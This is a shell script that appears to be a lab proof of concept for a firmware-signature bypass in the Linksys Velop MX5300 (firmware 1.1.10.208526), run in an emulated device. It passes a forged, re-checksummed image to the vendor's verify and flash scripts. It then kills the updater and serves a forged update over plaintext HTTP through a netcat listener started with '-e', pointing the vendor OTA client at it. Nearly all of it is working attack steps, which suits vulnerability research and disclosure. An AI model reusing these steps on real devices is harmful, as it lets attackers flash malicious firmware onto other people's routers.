#!/bin/sh
# Guest-side PoC transcript for B08-03 (Linksys Velop MX5300, firmware 1.1.10.208526).
# Runs inside the emulated device once the vendor userland is up. stdout/stderr of this script
# are the virtio-serial port "lab.poc" (already open: do not re-open the device, it allows one
# user). No firmware file is modified. The vendor fwcc/update scripts write their "Debug" lines
# to /dev/console, so every vendor call is bracketed by "[lab-poc] BEGIN/END <name>" console
# markers; the host merges those console lines into the transcript (poc/emu/make_transcripts.py).
export PATH=/bin:/sbin:/usr/bin:/usr/sbin
export LC_ALL=C
say() { echo "$*"; }
cmark() { echo "[lab-poc] $*" > /dev/console; }
trailer() { tail -c 256 "$1" | cut -b 1-9,33-40,41 | tr '\n' ' '; echo; }

# wait for the firmware's own lighttpd (vendor /sbin/init has configured br0 by then)
i=0
while [ $i -lt 70 ]; do
    netstat -lnt 2>/dev/null | grep -q ':80 ' && break
    sleep 3
    i=$((i + 1))
done
sleep 8
say "=== LAB POC BEGIN ==="
say "guest: $(uname -m) product=$(cat /etc/product) /etc/version=$(cat /etc/version) uptime=$(cut -d. -f1 /proc/uptime)s"
say "vendor lighttpd listening on :80 -> $(netstat -lnt | grep -c ':80 ') socket(s); firmware-started fwupd processes: $(pidof fwupd | wc -w)"

say "--- [1] signature-verification facilities in this production image ---"
say '$ ls -l /etc/fwcaps.sig /etc/keydata'
ls -l /etc/fwcaps.sig /etc/keydata 2>&1
say '$ which gpg fwkey'
which gpg fwkey 2>&1
say "[exit=$?]"
say "\$ syscfg get fwup_gpg_mode / fwup_altserver_uri"
echo "fwup_gpg_mode='$(syscfg get fwup_gpg_mode)'  fwup_altserver_uri='$(syscfg get fwup_altserver_uri)'"

if [ -f /lab/skip-gate ]; then
    say "--- [2]-[4] skipped in this run (lab/skip-gate); see poc_gate_transcript.txt ---"
else
    say "--- [2] forged image (built on the host with poc/forge_linksys_img.py) ---"
    say '$ tail -c 256 restamped.img | cut -b 1-9,33-40,41      # .LINKSYS. magic | checksum field | sign_type'
    echo "restamped.img: $(trailer /lab/poc/restamped.img)"
    say '$ sha256sum /lab/poc/restamped.img'
    sha256sum /lab/poc/restamped.img 2>&1
    say '$ cp restamped.img /tmp/stale.img; printf 5272FD9A > trailer checksum field      # control'
    cp /lab/poc/restamped.img /tmp/stale.img
    n=$(stat -c%s /tmp/stale.img)
    printf '5272FD9A' | dd of=/tmp/stale.img bs=1 seek=$((n - 256 + 32)) conv=notrunc 2>/dev/null
    echo "stale.img:    $(trailer /tmp/stale.img)   (same content, stock checksum -> must be rejected)"

    say "--- [3] vendor gate: /usr/sbin/fwcc verify_signature (fwcc:264-270 -> verify_linksys_header) ---"
    say '$ /usr/sbin/fwcc verify_signature /tmp/stale.img'
    cmark "BEGIN fwcc-stale"
    /usr/sbin/fwcc verify_signature /tmp/stale.img 2>&1
    say "[exit=$?]"
    cmark "END fwcc-stale"
    say '$ /usr/sbin/fwcc verify_signature /lab/poc/restamped.img'
    cmark "BEGIN fwcc-restamped"
    /usr/sbin/fwcc verify_signature /lab/poc/restamped.img 2>&1
    say "[exit=$?]"
    cmark "END fwcc-restamped"

    say "--- [4] web-upload flash script /usr/sbin/update (update:62 -> flash_erase/nandwrite :44,:47) ---"
    say '$ /usr/sbin/update /lab/poc/restamped.img'
    cmark "BEGIN update-restamped"
    /usr/sbin/update /lab/poc/restamped.img 2>&1
    say "[exit=$?]"
    cmark "END update-restamped"

fi

say "--- [5] OTA path: vendor fwupd -m 2 -u http://127.0.0.1:8090 (attacker server, plaintext HTTP) ---"
say "fake update server in the guest: nc -ll -p 8090 -e /lab/www/serve.sh (logs /tmp/lab-access.log)"
for p in $(pidof fwupd); do kill "$p" 2>/dev/null; done
: > /tmp/lab-access.log
nc -ll -p 8090 -e /lab/www/serve.sh &      # 8090: no vendor listener (lighttpd owns 80/443/8080)
sleep 1
say "listening:$(netstat -lnt | grep ':8090 ' | tr -s ' ')"
say '$ fwupd -m 2 -u http://127.0.0.1:8090 -d'
say "--- fwupd output (streamed) ---"
cmark "BEGIN fwupd"
timeout -t 260 fwupd -m 2 -u http://127.0.0.1:8090 -d 2>&1
say "[fwupd exit=$?]"
cmark "END fwupd"
say "--- fake update server access log (/tmp/lab-access.log) ---"
cat /tmp/lab-access.log 2>&1
say "--- file(s) the vendor updater downloaded ---"
for f in /tmp/var/downloads/* /tmp/var/config/downloads/*; do
    [ -f "$f" ] && echo "$f  size=$(stat -c%s "$f")  trailer: $(trailer "$f")"
done
say "--- syslog excerpt (autofwup / fwupd) ---"
logread 2>/dev/null | grep -E 'autofwup|fwupd' | tail -12
say "=== LAB POC END ==="
